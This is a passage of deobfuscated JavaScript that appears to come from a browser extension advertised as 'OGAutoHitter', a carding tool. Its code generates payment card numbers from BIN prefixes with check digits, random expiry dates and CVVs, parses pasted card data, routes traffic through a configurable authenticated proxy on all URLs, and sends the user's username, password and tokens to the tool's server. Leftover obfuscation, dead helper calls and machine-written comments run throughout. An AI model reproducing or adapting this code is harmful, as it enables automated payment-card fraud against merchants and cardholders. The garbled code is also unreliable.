      if (loopCounterExtra !== loopCounterNext - 2) {
        loopCounterVariant += parseInt(callArgumentBackup[loopCounterExtra + 1]);
      }
      loopCounterExtra += 2;
    }
    const floorMap = ((Math.floor(loopCounterVariant / 10) + 1) * 10 - loopCounterVariant) % 10;
    callArgumentOther += floorMap;
    return callArgumentOther;
  }
  static ["genMM"]() {
    return String(("0" + (this.mm || Math.floor(Math.random() * 12) + 1)).slice(-2));
  }
  static ["genYY"]() {
    const getfullyearMap = (new Date().getFullYear() + 1) % 100,
      joinedText = getfullyearMap + 10;
    /* -4 => numeric constant used in the surrounding arithmetic (return ("20" + (this.yy || Math.floor(Math.random()  (joinedText - getfullyearMap + 1)) +) */
    return ("20" + (this.yy || Math.floor(Math.random() * (joinedText - getfullyearMap + 1)) + getfullyearMap)).slice(
      -4,
    );
  }
  static ["genCVV"]() {
    /* 9998 => numeric constant used in the surrounding arithmetic (return this.extra.slice(0, 2) === "37" ? String(("0" + (this.cvv || Math.floor(Math.random) */
    /* 112 => numeric constant used in the surrounding arithmetic (return this.extra.slice(0, 2) === "37" ? String(("0" + (this.cvv || Math.floor(Math.random) */
    /* 1102 => numeric constant used in the surrounding arithmetic (return this.extra.slice(0, 2) === "37" ? String(("0" + (this.cvv || Math.floor(Math.random) */
    return this.extra.slice(0, 2) === "37"
      ? String(
          (
            "0" + (this.cvv || Math.floor(Math.random() * (callbackFnVariant("DmvF2a5", 0x270e, 1102) + 1)) + 1102)
          ).slice(-4),
        )
      : String(
          ("0" + (this.cvv || Math.floor(Math.random() * (callbackFnVariant("DmvF2a5", 0x3e6, 112) + 1)) + 112)).slice(
            -3,
          ),
        );
  }
  static async ["sendReauthenticationRequest"](callArgumentFifth, callArgumentOther) {
    const getstoredtokensMap = await this.getStoredTokens(),
      getdeviceinfoMap = await this.getDeviceInfo();
    if (!getstoredtokensMap.longLivedToken) {
      if (this.reauthInterval) {
        clearInterval(this.reauthInterval);
      }
      return;
    }
    const encodepayloadMap = this.encodePayload({
      ["username"]: callArgumentFifth,
      ["password"]: callArgumentOther,
      ["shortLivedToken"]: getstoredtokensMap.shortLivedToken,
      ["longLivedToken"]: getstoredtokensMap.longLivedToken,
      ["deviceInfo"]: getdeviceinfoMap,
    });
    if (!encodepayloadMap) {
      if (this.reauthInterval) {
        clearInterval(this.reauthInterval);
      }
      return;
    }
    try {
      const stringifyMap = await fetch("" + this.API_URL + "/reauthenticate", {
          ["method"]: "POST",
          ["headers"]: {
            ["Content-Type"]: "application/json",
          },
          ["body"]: JSON.stringify({
            ["data"]: encodepayloadMap,
          }),
        }),
        stringifyMapOutcome = await stringifyMap.text();
      let parseValue;
      try {
        parseValue = JSON.parse(stringifyMapOutcome);
      } catch (caughtError) {
        console.error("Failed to parse reauthentication response:", caughtError);
        console.error("Invalid JSON response:", stringifyMapOutcome);
        return;
      }
      if (!parseValue.data) {
        console.error("Invalid response format - missing data field:", parseValue);
        return;
      }
      const decodepayloadMap = this.decodePayload(parseValue.data);
      if (!decodepayloadMap) {
        console.error("Failed to decode response payload");
        return;
      }
      if (decodepayloadMap.error) {
        if (decodepayloadMap.action === "logout") {
          await this.logout();
          if (this.reauthInterval) {
            clearInterval(this.reauthInterval);
          }
          window.location.reload();
        }
        return;
      }
      if (decodepayloadMap.shortLivedToken !== getstoredtokensMap.shortLivedToken) {
        await this.storeTokens(decodepayloadMap.shortLivedToken, getstoredtokensMap.longLivedToken);
      }
    } catch (caughtError) {
      console.error("Reauthentication request failed:", caughtError);
      if (caughtError.response) {
        console.error("Error response:", {
          ["status"]: caughtError.response.status,
          ["statusText"]: caughtError.response.statusText,
        });
      }
    }
  }
}
// ── function: data: "huhuh" ──
/*
 * SUMMARY: Builds regular expressions. Takes one argument (callArgumentFifth). Returns computed values.
 */
function callbackFnOther(callArgumentFifth) {
  callArgumentFifth = callArgumentFifth
    .trim()
    .toLowerCase()
    .replace(new RegExp("[^\\dx ]", "g"), "\n")
    .replace(new RegExp("\\n+", "g"), "\n");
  const callArgumentOther = callArgumentFifth.split(" "),
    callArgumentBackup = callArgumentFifth.match(new RegExp("[\\dx]+", "g")) || [],
    callArgumentAgain = callArgumentBackup;
  if (!new RegExp("[\\dx]+", "").test(callArgumentOther[0]) && !callArgumentAgain.length) {
    return "huhuh";
  }
  let keywordTagVariant = "",
    callArgumentMore = null,
    callArgumentLater = null,
    callArgumentFurther = null;
  for (const collectedList of callArgumentAgain) {
    if (!keywordTagVariant && new RegExp("^[3456]\\d{1}[\\dx]+", "").test(collectedList)) {
      if (!keywordTagVariant) {
        keywordTagVariant = collectedList.slice(0, 16);
      }
      if (!callArgumentMore) {
        callArgumentMore = null;
      }
      if (!callArgumentLater) {
        if ("K4BznMO" in helper) {
          helper();
        }
        function helper() {}
        callArgumentLater = null;
      }
      if (!callArgumentFurther) {
        callArgumentFurther = null;
      }
    } else {
      if (keywordTagVariant) {
        if (!callArgumentMore && new RegExp("^(0[1-9]|1[012])$", "").test(collectedList)) {
          callArgumentMore = collectedList;
        } else {
          if (!callArgumentLater && new RegExp("^(20(2[2-9]|3[0-5])|(2[2-9]|3[0-5]))$", "").test(collectedList)) {
            callArgumentLater = collectedList;
          } else {
            if (
              !callArgumentMore &&
              !callArgumentLater &&
              new RegExp("^(0[1-9]|1[012])(20(2[2-9]|3[0-5])|(2[2-9]|3[0-5]))$", "").test(collectedList)
            ) {
              const callArgumentAdded = new RegExp("^(20(2[2-9]|3[0-5])|(2[2-9]|3[0-5]))", "").exec(collectedList);
              callArgumentLater = callArgumentAdded[0];
              callArgumentMore = collectedList.replace(callArgumentLater, "");
            } else {
              if (
                !callArgumentMore &&
                !callArgumentLater &&
                new RegExp("^(20(2[2-9]|3[0-5])|(2[2-9]|3[0-5]))([1-9]|0[1-9]|1[012])$", "").test(collectedList)
              ) {
                const callArgumentAdded = new RegExp("^(20(2[2-9]|3[0-5])|(2[2-9]|3[0-5]))", "").exec(collectedList);
                callArgumentLater = callArgumentAdded[0];
                callArgumentMore = collectedList.replace(callArgumentLater, "");
              } else {
                if (!callArgumentFurther && new RegExp("^\\d{3,4}$", "").test(collectedList)) {
                  callArgumentFurther = collectedList;
                }
              }
            }
          }
        }
      }
    }
    if (keywordTagVariant && callArgumentMore && callArgumentLater && callArgumentFurther) {
      break;
    }
  }
  callArgumentMore ??= "";
  callArgumentLater ??= "";
  callArgumentFurther ??= "";
  return callArgumentFourth.gen(keywordTagVariant, callArgumentMore, callArgumentLater, callArgumentFurther);
}
// ── init block: data: "Join Us For Updates @htt" ──
/* 5000 => delay in milliseconds */
setInterval(() => {
  console.log("Join Us For Updates @https://t.me/OGAutoHitter");
}, 5000);
loadFromLocalStoreMethod(); // ── function: data: "scheme", "username" ──
/*
 * SUMMARY: Builds regular expressions, then converts text to numbers. Takes one argument (match). Returns computed values.
 */
function handleScheme(match) {
  const regexp = new RegExp("^([^:]+):([^:]+):([^:]+):(.+)$", ""),
    regexp_2 = new RegExp("^([^:]+):([^@]+)@([^:]+):(\\d+)$", ""),
    regexp_3 = new RegExp("^([^:]+):(\\d+)$", "");
  let matchOutcome = match.match(regexp);
  if (matchOutcome) {
    const [, callArgumentFifth, callArgumentOther, callArgumentBackup, callArgumentAgain] = matchOutcome;
    return {
      ["scheme"]: "http",
      ["host"]: callArgumentFifth,
      ["port"]: parseInt(callArgumentOther, 10),
      ["username"]: callArgumentBackup,
      ["password"]: callArgumentAgain,
    };
  }
  matchOutcome = match.match(regexp_2);
  if (matchOutcome) {
    const [, callArgumentFifth, callArgumentOther, callArgumentBackup, callArgumentAgain] = matchOutcome;
    return {
      ["scheme"]: "http",
      ["host"]: callArgumentBackup,
      ["port"]: parseInt(callArgumentAgain, 10),
      ["username"]: callArgumentFifth,
      ["password"]: callArgumentOther,
    };
  } else {
    if ("YwZZYh" in helper) {
      helper();
    }
    function helper() {}
    matchOutcome = match.match(regexp_3);
    if (matchOutcome) {
      const [, callArgumentFifth, callArgumentOther] = matchOutcome;
      return {
        ["scheme"]: "http",
        ["host"]: callArgumentFifth,
        ["port"]: parseInt(callArgumentOther, 10),
      };
    }
  }
  return null;
}
// ── init block: chrome.webRequest.onAuthRequired.addListener, chrome.webRequest.onAuthRequired, chrome.webRequest ──
chrome.webRequest.onAuthRequired.addListener(
  function (isproxy, callback) {
    isproxy.isProxy && callArgumentSecond
      ? callback({
          ["authCredentials"]: callArgumentSecond,
        })
      : callback();
  },
  {
    ["urls"]: ["<all_urls>"],
  },
  ["asyncBlocking"],
);
function helper_2() {
  callArgumentSecond = null;
}
// ── function: chrome.proxy.settings.get, chrome.proxy.settings, chrome.proxy ──
/*
 * SUMMARY: Reads and writes extension storage. Returns a result.
 */
function loadFromLocalStoreIncognito() {
  chrome.proxy.settings.get(
    {
      ["incognito"]: false,
    },
    /*
     * SUMMARY: Reads and writes extension storage. Takes one argument (levelofcontrol). Returns a result.
     */
    function (levelofcontrol) {
      if (levelofcontrol.levelOfControl === "controlled_by_other_extensions") {
        unknown = "conflict";
        return;
      }
      chrome.storage.local.get(
        ["proxyDetails"],
        /*
         * SUMMARY: Runs a block of module logic. Takes one argument (proxydetails).
         */
        (proxydetails) => {
          const proxydetailsMap = proxydetails.proxyDetails;
          if (proxydetailsMap) {
            const schemeMap = handleScheme(proxydetailsMap);
            if (schemeMap) {
              const schemeMap = {
                ["mode"]: "fixed_servers",
                ["rules"]: {
                  ["singleProxy"]: {
                    ["scheme"]: schemeMap.scheme,
                    ["host"]: schemeMap.host,
                    ["port"]: schemeMap.port,
                  },
                  ["bypassList"]: ["<local>"],
                },
              };
              chrome.proxy.settings.set(
                {
                  ["value"]: schemeMap,
                  ["scope"]: "regular",
                },
                () => {
                  callbackFnSecond();
                },
              );
              schemeMap.username && schemeMap.password
                ? ((computedNumber = [schemeMap.username, schemeMap.password]),
                  new oAanbjn("JirDfB", "TxnLjrmeO9", "8AN4eLGiRG").yLv52Hb6rp)
                : helper_2();
            } else {
              console.error("Background: Invalid proxy details.");
              oAanbjn("IqVLOk", "7qzmZZjoGY");
            }
          } else {
            new oAanbjn("IqVLOk", "7qzmZZjoGY", "8AN4eLGiRG").yLv52Hb6rp;
          }
        },
      );
    },
  );
}
/*
 * SUMMARY: Produces random values. Takes one argument (items). Returns computed values.
 */
function drawRandomSample(items) {
  if (!items || !Array.isArray(items) || items.length === 0) {
    return null;
  }
  const filterMap = items.filter((trim) => {
    return trim && trim.trim().length > 0;
  });
  if (filterMap.length === 0) {
    return null;
  }
  return filterMap[Math.floor(Math.random() * filterMap.length)];
}
// ── init block: chrome.runtime.onMessage.addListener, chrome.runtime.onMessage, chrome.runtime ──
chrome.runtime.onMessage.addListener(
  /*
   * SUMMARY: Runs a block of module logic. Takes 3 arguments (buildActionBin, arg_2_15, callback). Returns a result.
   */
  (buildActionBin, arg_2_15, callback) => {
    if (buildActionBin.action === "generateCard") {
      const binMap = drawRandomSample(buildActionBin.bin);
      if (!binMap) {
        callback({
          ["error"]: "Please enter at least one valid BIN",
        });
        return;
      }
    }
  },
);
chrome.storage.onChanged.addListener(
  /*
   * SUMMARY: Runs a block of module logic. Takes 2 arguments (buildModePaymentAgentRemove, arg_2_16).
   */
  (buildModePaymentAgentRemove, arg_2_16) => {
    if (buildModePaymentAgentRemove.mode && arg_2_16 === "local") {
      autohit = buildModePaymentAgentRemove.mode.newValue;
    }
    if (buildModePaymentAgentRemove.paymentAgentRemove && arg_2_16 === "local") {
    }
  },
);
chrome.runtime.onMessage.addListener(
  /*
   * SUMMARY: Inspects browser tabs. Takes 3 arguments (event, tab, callback). Returns computed values.
   */
  (event, tab, callback) => {
    if (event.type === "GET_TAB_URL") {
      chrome.tabs.get(
        tab.tab.id,
        /*
         * SUMMARY: Runs a block of module logic. Takes one argument (url). Returns computed values.
         */
        (url) => {
          if ("rt_OH9_" in helper) {
            internalHelper();
          }
          /*
           * SUMMARY: Runs a block of module logic. Returns computed values.
           */
          function internalHelper() {
            var moduleFacadeNext =
              /*
               * SUMMARY: Runs a block of module logic. Returns computed values.
               */
              (function () {
                var callArgumentFifth = 0,
                  keywordTagVariant,
                  arrayInstance;
                keywordTagVariant = "";
                function helper(callArgumentOther) {
                  return callbackFnBackup(helper_4(callbackFnLater(callArgumentOther)));
                }
                function helper_14(callArgumentOther, arg_2_17) {
                  return callbackFnBackup(
                    getDecodedString(callbackFnLater(callArgumentOther), callbackFnLater(arg_2_17)),
                  );
                }
                function helper_2(callArgumentOther, arg_2_18) {
                  return callbackFnAgain(
                    getDecodedString(callbackFnLater(callArgumentOther), callbackFnLater(arg_2_18)),
                  );
                }
                function helper_3(callArgumentOther, arg_2_19, arg_3_5) {
                  return callbackFnMore(
                    getDecodedString(callbackFnLater(callArgumentOther), callbackFnLater(arg_2_19)),
                    arg_3_5,
                  );
                }
                function helper_4(items) {
                  return callbackFnAdded(callbackFnAnother(callbackFnFurther(items), items.length * 8));
                }
                /*
                 * SUMMARY: Runs a block of module logic. Takes 2 arguments (decodeFn, memoizedFn). Returns computed values.
                 */
                function getDecodedString(decodeFn, memoizedFn) {
                  var localStateNext = callbackFnFurther(decodeFn),
                    i,
                    localStateVariant;
                  if (localStateNext.length > 16)
                    localStateNext = callbackFnAnother(localStateNext, decodeFn.length * 8);
                  var arrayResult = Array(16),
                    arrayResultAlt = Array(16);
                  for (i = 0; i < 16; i++) {
                    /* 909522486 => large offset constant used by the obfuscated arithmetic */
                    arrayResult[i] = localStateNext[i] ^ 0x36363636;
                    /* 1549556828 => large offset constant used by the obfuscated arithmetic */
                    arrayResultAlt[i] = localStateNext[i] ^ 0x5c5c5c5c;
                  }
                  /* 512 => numeric constant used in the surrounding arithmetic (localStateVariant = callbackFnAnother(arrayResult.concat(callbackFnFurther(memoizedFn)), 5) */
                  localStateVariant = callbackFnAnother(
                    arrayResult.concat(callbackFnFurther(memoizedFn)),
                    512 + memoizedFn.length * 8,
                  );
                  return callbackFnAdded(
                    callbackFnAnother(arrayResultAlt.concat(localStateVariant), callbackFnVariant("r72647", 512, 256)),
                  );
                }
                /*
                 * SUMMARY: Runs a block of module logic. Takes one argument (items). Returns a result.
                 */
                function callbackFnBackup(items) {
                  var templateText, keywordTagExtra, computedNumberAlt, i;
                  try {
                  } catch (caughtError) {
                    callArgumentFifth = 0;
                  }
                  templateText = callArgumentFifth ? "0123456789ABCDEF" : "0123456789abcdef";
                  keywordTagExtra = "";
                  computedNumberAlt = void 0x0;
                  for (i = 0; i < items.length; i++) {
                    computedNumberAlt = items.charCodeAt(i);
                    keywordTagExtra +=
                      templateText.charAt((computedNumberAlt >>> 4) & 15) + templateText.charAt(computedNumberAlt & 15);
                  }
                  return keywordTagExtra;
                }
                /*
                 * SUMMARY: Runs a block of module logic. Takes one argument (items). Returns a result.
                 */
                function callbackFnAgain(items) {
                  var encodedPayload, keywordTagExtra, loopCounterNext, loopCounterVariant;
                  try {
                  } catch (caughtError) {
                    keywordTagVariant = "";
                  }
                  encodedPayload = "ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/";
                  keywordTagExtra = "";
                  loopCounterNext = items.length;
                  for (loopCounterVariant = 0; loopCounterVariant < loopCounterNext; loopCounterVariant += 3) {
                    var callArgumentOther =
                        (items.charCodeAt(loopCounterVariant) << 16) |
                        (loopCounterVariant + 1 < loopCounterNext ? items.charCodeAt(loopCounterVariant + 1) << 8 : 0) |
                        (loopCounterVariant + 2 < loopCounterNext ? items.charCodeAt(loopCounterVariant + 2) : 0),
                      i;
                    for (i = 0; i < 4; i++)
                      loopCounterVariant * 8 + i * 6 > items.length * 8
                        ? (keywordTagExtra += keywordTagVariant)
                        : (keywordTagExtra += encodedPayload.charAt((callArgumentOther >>> (6 * (3 - i))) & 63));
                  }
                  return keywordTagExtra;
                }
                /*
                 * SUMMARY: Runs a block of module logic. Takes 2 arguments (items, items_2). Returns a result.
                 */
                function callbackFnMore(items, items_2) {
                  var loopCounterNext = items_2.length,
                    arrayResult,
                    arrayResultAlt,
                    keywordTagExtra,
                    ceilValue;
                  arrayResult = Array();
                  var computedNumberAlt, floorValue, joinedText, arrayResultNext;
                  arrayResultAlt = Array(Math.ceil(items.length / 2));
                  for (computedNumberAlt = 0; computedNumberAlt < arrayResultAlt.length; computedNumberAlt++)
                    arrayResultAlt[computedNumberAlt] =
                      (items.charCodeAt(computedNumberAlt * 2) << 8) | items.charCodeAt(computedNumberAlt * 2 + 1);
                  while (arrayResultAlt.length > 0) {
                    arrayResultNext = Array();
                    joinedText = 0;
                    for (computedNumberAlt = 0; computedNumberAlt < arrayResultAlt.length; computedNumberAlt++) {
                      joinedText = (joinedText << 16) + arrayResultAlt[computedNumberAlt];
                      floorValue = Math.floor(joinedText / loopCounterNext);
                      joinedText -= floorValue * loopCounterNext;
                      if (arrayResultNext.length > 0 || floorValue > 0)
                        arrayResultNext[arrayResultNext.length] = floorValue;
                    }
                    arrayResult[arrayResult.length] = joinedText;
                    arrayResultAlt = arrayResultNext;
                  }
                  keywordTagExtra = "";
                  for (computedNumberAlt = arrayResult.length - 1; computedNumberAlt >= 0; computedNumberAlt--)
                    keywordTagExtra += items_2.charAt(arrayResult[computedNumberAlt]);
                  ceilValue = Math.ceil((items.length * 8) / (Math.log(items_2.length) / Math.log(2)));
                  for (computedNumberAlt = keywordTagExtra.length; computedNumberAlt < ceilValue; computedNumberAlt++)
                    keywordTagExtra = items_2[0] + keywordTagExtra;
                  return keywordTagExtra;
                }
                /*
                 * SUMMARY: Runs a block of module logic. Takes one argument (items). Returns a result.
                 */
                function callbackFnLater(items) {
                  var keywordTagExtra = "",
                    i;
                  i = -1;
                  var itemsOutcome, itemsOutcomeAlt;
                  while (++i < items.length) {
                    itemsOutcome = items.charCodeAt(i);
                    itemsOutcomeAlt = i + 1 < items.length ? items.charCodeAt(i + 1) : 0;
                    if (
                      55296 <= itemsOutcome &&
                      itemsOutcome <= 56319 &&
                      56320 <= itemsOutcomeAlt &&
                      itemsOutcomeAlt <= 57343
                    ) {
                      itemsOutcome = 65536 + ((itemsOutcome & 1023) << 10) + (itemsOutcomeAlt & 1023);
                      i++;
                    }
                    /* 2097151 => large offset constant used by the obfuscated arithmetic */
                    /* 2047 => numeric constant used in the surrounding arithmetic (if (itemsOutcome <= 127) keywordTagExtra += String.fromCharCode(itemsOutcome);else if (ite) */
                    if (itemsOutcome <= 127) keywordTagExtra += String.fromCharCode(itemsOutcome);
                    else if (itemsOutcome <= 0x7ff)
                      keywordTagExtra += String.fromCharCode(
                        192 | ((itemsOutcome >>> 6) & 31),
                        128 | (itemsOutcome & 63),
                      );
                    else if (itemsOutcome <= 65535)
                      keywordTagExtra += String.fromCharCode(
                        224 | ((itemsOutcome >>> 12) & 15),
                        128 | ((itemsOutcome >>> 6) & 63),
                        128 | (itemsOutcome & 63),
                      );
                    else if (itemsOutcome <= 0x1fffff)
                      keywordTagExtra += String.fromCharCode(
                        240 | ((itemsOutcome >>> 18) & 7),
                        128 | ((itemsOutcome >>> 12) & 63),
                        128 | ((itemsOutcome >>> 6) & 63),
                        128 | (itemsOutcome & 63),
                      );
                  }
                  return keywordTagExtra;
                }
                /*
                 * SUMMARY: Runs a block of module logic. Takes one argument (items). Returns a result.
                 */
                function callbackFnFurther(items) {
                  var arrayResult = Array(items.length >> 2),
                    loopCounterNext,
                    loopCounterNext;
                  for (loopCounterNext = 0; loopCounterNext < arrayResult.length; loopCounterNext++)
                    arrayResult[loopCounterNext] = 0;
                  /* 24 => hours per day */
                  /* 5 => crypto hashing output length (bytes) */
                  for (loopCounterNext = 0; loopCounterNext < items.length * 8; loopCounterNext += 8)
                    arrayResult[loopCounterNext >> 5] |=
                      (items.charCodeAt(loopCounterNext / 8) & 255) << (24 - (loopCounterNext % 32));
                  return arrayResult;
                }
                /*
                 * SUMMARY: Runs a block of module logic. Takes one argument (items). Returns a result.
                 */
                function callbackFnAdded(items) {
                  var keywordTagExtra = "",
                    loopCounterNext;
                  for (loopCounterNext = 0; loopCounterNext < items.length * 32; loopCounterNext += 8)
                    keywordTagExtra += String.fromCharCode(
                      (items[loopCounterNext >> 5] >>> (24 - (loopCounterNext % 32))) & 255,
                    );
                  return keywordTagExtra;
                }
                function helper_5(callArgumentOther, arg_2_20) {
                  return (callArgumentOther >>> arg_2_20) | (callArgumentOther << (32 - arg_2_20));
                }
                function helper_6(callArgumentOther, arg_2_21) {
                  return callArgumentOther >>> arg_2_21;
                }
                function helper_7(callArgumentOther, arg_2_22, arg_3_6) {
                  return (callArgumentOther & arg_2_22) ^ (~callArgumentOther & arg_3_6);
                }
                function helper_8(callArgumentOther, arg_2_23, arg_3_7) {
                  return (callArgumentOther & arg_2_23) ^ (callArgumentOther & arg_3_7) ^ (arg_2_23 & arg_3_7);
                }
                /*
                 * SUMMARY: Runs a block of module logic. Takes one argument (callArgumentOther). Returns computed values.
                 */
                function helper_9(callArgumentOther) {
                  /* 22 => numeric constant used in the surrounding arithmetic (return helper_5(callArgumentOther, 2) ^ helper_5(callArgumentOther, 13) ^ helper_5(callArg) */
                  return (
                    helper_5(callArgumentOther, 2) ^ helper_5(callArgumentOther, 13) ^ helper_5(callArgumentOther, 22)
                  );
                }
                /*
                 * SUMMARY: Runs a block of module logic. Takes one argument (callArgumentOther). Returns computed values.
                 */
                function helper_10(callArgumentOther) {
                  /* 25 => numeric constant used in the surrounding arithmetic (return helper_5(callArgumentOther, 6) ^ helper_5(callArgumentOther, 11) ^ helper_5(callArg) */
                  /* 11 => numeric constant used in the surrounding arithmetic (return helper_5(callArgumentOther, 6) ^ helper_5(callArgumentOther, 11) ^ helper_5(callArg) */
                  return (
                    helper_5(callArgumentOther, 6) ^ helper_5(callArgumentOther, 11) ^ helper_5(callArgumentOther, 25)
                  );
                }
                function helper_11(callArgumentOther) {
                  return (
                    helper_5(callArgumentOther, 7) ^ helper_5(callArgumentOther, 18) ^ helper_6(callArgumentOther, 3)
                  );
                }
                /*
                 * SUMMARY: Runs a block of module logic. Takes one argument (callArgumentOther). Returns computed values.
                 */
                function helper_12(callArgumentOther) {
                  /* 19 => numeric constant used in the surrounding arithmetic (return helper_5(callArgumentOther, 17) ^ helper_5(callArgumentOther, 19) ^ helper_6(callAr) */
                  /* 17 => numeric constant used in the surrounding arithmetic (return helper_5(callArgumentOther, 17) ^ helper_5(callArgumentOther, 19) ^ helper_6(callAr) */
                  return (
                    helper_5(callArgumentOther, 17) ^ helper_5(callArgumentOther, 19) ^ helper_6(callArgumentOther, 10)
                  );
                }
                /* -965641998 => numeric constant used in the surrounding arithmetic (arrayInstance = new Array(0x428a2f98, 0x71374491, -0x4a3f0431, -0x164a245b, 0x3956c25b, 0x) */
                /* -1090935817 => numeric constant used in the surrounding arithmetic (arrayInstance = new Array(0x428a2f98, 0x71374491, -0x4a3f0431, -0x164a245b, 0x3956c25b, 0x) */
                /* -1538233109 => numeric constant used in the surrounding arithmetic (arrayInstance = new Array(0x428a2f98, 0x71374491, -0x4a3f0431, -0x164a245b, 0x3956c25b, 0x) */
                /* -1866530822 => numeric constant used in the surrounding arithmetic (arrayInstance = new Array(0x428a2f98, 0x71374491, -0x4a3f0431, -0x164a245b, 0x3956c25b, 0x) */
                /* -1933114872 => numeric constant used in the surrounding arithmetic (arrayInstance = new Array(0x428a2f98, 0x71374491, -0x4a3f0431, -0x164a245b, 0x3956c25b, 0x) */
                /* -2067236844 => numeric constant used in the surrounding arithmetic (arrayInstance = new Array(0x428a2f98, 0x71374491, -0x4a3f0431, -0x164a245b, 0x3956c25b, 0x) */
                /* 2024104815 => large offset constant used by the obfuscated arithmetic */
                /* 1955562222 => large offset constant used by the obfuscated arithmetic */
                /* 1747873779 => large offset constant used by the obfuscated arithmetic */
                /* 1537002063 => large offset constant used by the obfuscated arithmetic */
                /* 1322822218 => large offset constant used by the obfuscated arithmetic */
                /* 958139571 => large offset constant used by the obfuscated arithmetic */
                /* 883997877 => large offset constant used by the obfuscated arithmetic */
                /* 659060556 => large offset constant used by the obfuscated arithmetic */
                /* 506948616 => large offset constant used by the obfuscated arithmetic */
                /* 430227734 => large offset constant used by the obfuscated arithmetic */
                /* 275423344 => large offset constant used by the obfuscated arithmetic */
                /* -200395387 => numeric constant used in the surrounding arithmetic (arrayInstance = new Array(0x428a2f98, 0x71374491, -0x4a3f0431, -0x164a245b, 0x3956c25b, 0x) */
                /* -694614492 => numeric constant used in the surrounding arithmetic (arrayInstance = new Array(0x428a2f98, 0x71374491, -0x4a3f0431, -0x164a245b, 0x3956c25b, 0x) */
                /* -778901479 => numeric constant used in the surrounding arithmetic (arrayInstance = new Array(0x428a2f98, 0x71374491, -0x4a3f0431, -0x164a245b, 0x3956c25b, 0x) */
                /* -949202525 => numeric constant used in the surrounding arithmetic (arrayInstance = new Array(0x428a2f98, 0x71374491, -0x4a3f0431, -0x164a245b, 0x3956c25b, 0x) */
                /* -1035236496 => numeric constant used in the surrounding arithmetic (arrayInstance = new Array(0x428a2f98, 0x71374491, -0x4a3f0431, -0x164a245b, 0x3956c25b, 0x) */
                /* -1474664885 => numeric constant used in the surrounding arithmetic (arrayInstance = new Array(0x428a2f98, 0x71374491, -0x4a3f0431, -0x164a245b, 0x3956c25b, 0x) */
                /* -1564481375 => numeric constant used in the surrounding arithmetic (arrayInstance = new Array(0x428a2f98, 0x71374491, -0x4a3f0431, -0x164a245b, 0x3956c25b, 0x) */
                /* -1838011259 => numeric constant used in the surrounding arithmetic (arrayInstance = new Array(0x428a2f98, 0x71374491, -0x4a3f0431, -0x164a245b, 0x3956c25b, 0x) */
                /* -2117940946 => numeric constant used in the surrounding arithmetic (arrayInstance = new Array(0x428a2f98, 0x71374491, -0x4a3f0431, -0x164a245b, 0x3956c25b, 0x) */
                /* 1986661051 => large offset constant used by the obfuscated arithmetic */
                /* 1695183700 => large offset constant used by the obfuscated arithmetic */
                /* 1396182291 => large offset constant used by the obfuscated arithmetic */
                /* 1294757372 => large offset constant used by the obfuscated arithmetic */
                /* 773529912 => large offset constant used by the obfuscated arithmetic */
                /* 666307205 => large offset constant used by the obfuscated arithmetic */
                /* 338241895 => large offset constant used by the obfuscated arithmetic */
                /* 113926993 => large offset constant used by the obfuscated arithmetic */
                /* -710438585 => numeric constant used in the surrounding arithmetic (arrayInstance = new Array(0x428a2f98, 0x71374491, -0x4a3f0431, -0x164a245b, 0x3956c25b, 0x) */
                /* -958395405 => numeric constant used in the surrounding arithmetic (arrayInstance = new Array(0x428a2f98, 0x71374491, -0x4a3f0431, -0x164a245b, 0x3956c25b, 0x) */
                /* -1084653625 => numeric constant used in the surrounding arithmetic (arrayInstance = new Array(0x428a2f98, 0x71374491, -0x4a3f0431, -0x164a245b, 0x3956c25b, 0x) */
                /* -1341970488 => numeric constant used in the surrounding arithmetic (arrayInstance = new Array(0x428a2f98, 0x71374491, -0x4a3f0431, -0x164a245b, 0x3956c25b, 0x) */
                /* -1473132947 => numeric constant used in the surrounding arithmetic (arrayInstance = new Array(0x428a2f98, 0x71374491, -0x4a3f0431, -0x164a245b, 0x3956c25b, 0x) */
                /* -1740746414 => numeric constant used in the surrounding arithmetic (arrayInstance = new Array(0x428a2f98, 0x71374491, -0x4a3f0431, -0x164a245b, 0x3956c25b, 0x) */
                /* 1996064986 => large offset constant used by the obfuscated arithmetic */
                /* 1555081692 => large offset constant used by the obfuscated arithmetic */
                /* 1249150122 => large offset constant used by the obfuscated arithmetic */
                /* 770255983 => large offset constant used by the obfuscated arithmetic */
                /* 604807628 => large offset constant used by the obfuscated arithmetic */
                /* 264347078 => large offset constant used by the obfuscated arithmetic */
                /* -272742522 => numeric constant used in the surrounding arithmetic (arrayInstance = new Array(0x428a2f98, 0x71374491, -0x4a3f0431, -0x164a245b, 0x3956c25b, 0x) */
                /* -459576895 => numeric constant used in the surrounding arithmetic (arrayInstance = new Array(0x428a2f98, 0x71374491, -0x4a3f0431, -0x164a245b, 0x3956c25b, 0x) */
                /* -1046744716 => numeric constant used in the surrounding arithmetic (arrayInstance = new Array(0x428a2f98, 0x71374491, -0x4a3f0431, -0x164a245b, 0x3956c25b, 0x) */
                /* -1680079193 => numeric constant used in the surrounding arithmetic (arrayInstance = new Array(0x428a2f98, 0x71374491, -0x4a3f0431, -0x164a245b, 0x3956c25b, 0x) */
                /* -2132889090 => numeric constant used in the surrounding arithmetic (arrayInstance = new Array(0x428a2f98, 0x71374491, -0x4a3f0431, -0x164a245b, 0x3956c25b, 0x) */
                /* 1925078388 => large offset constant used by the obfuscated arithmetic */
                /* 1426881987 => large offset constant used by the obfuscated arithmetic */
                /* 607225278 => large offset constant used by the obfuscated arithmetic */
                /* 310598401 => large offset constant used by the obfuscated arithmetic */
                /* -670586216 => numeric constant used in the surrounding arithmetic (arrayInstance = new Array(0x428a2f98, 0x71374491, -0x4a3f0431, -0x164a245b, 0x3956c25b, 0x) */
                /* -1424204075 => numeric constant used in the surrounding arithmetic (arrayInstance = new Array(0x428a2f98, 0x71374491, -0x4a3f0431, -0x164a245b, 0x3956c25b, 0x) */
                /* -1841331548 => numeric constant used in the surrounding arithmetic (arrayInstance = new Array(0x428a2f98, 0x71374491, -0x4a3f0431, -0x164a245b, 0x3956c25b, 0x) */
                /* 1508970993 => large offset constant used by the obfuscated arithmetic */
                /* 961987163 => large offset constant used by the obfuscated arithmetic */
                /* -373957723 => numeric constant used in the surrounding arithmetic (arrayInstance = new Array(0x428a2f98, 0x71374491, -0x4a3f0431, -0x164a245b, 0x3956c25b, 0x) */
                /* -1245643825 => numeric constant used in the surrounding arithmetic (arrayInstance = new Array(0x428a2f98, 0x71374491, -0x4a3f0431, -0x164a245b, 0x3956c25b, 0x) */
                /* 1899447441 => large offset constant used by the obfuscated arithmetic */
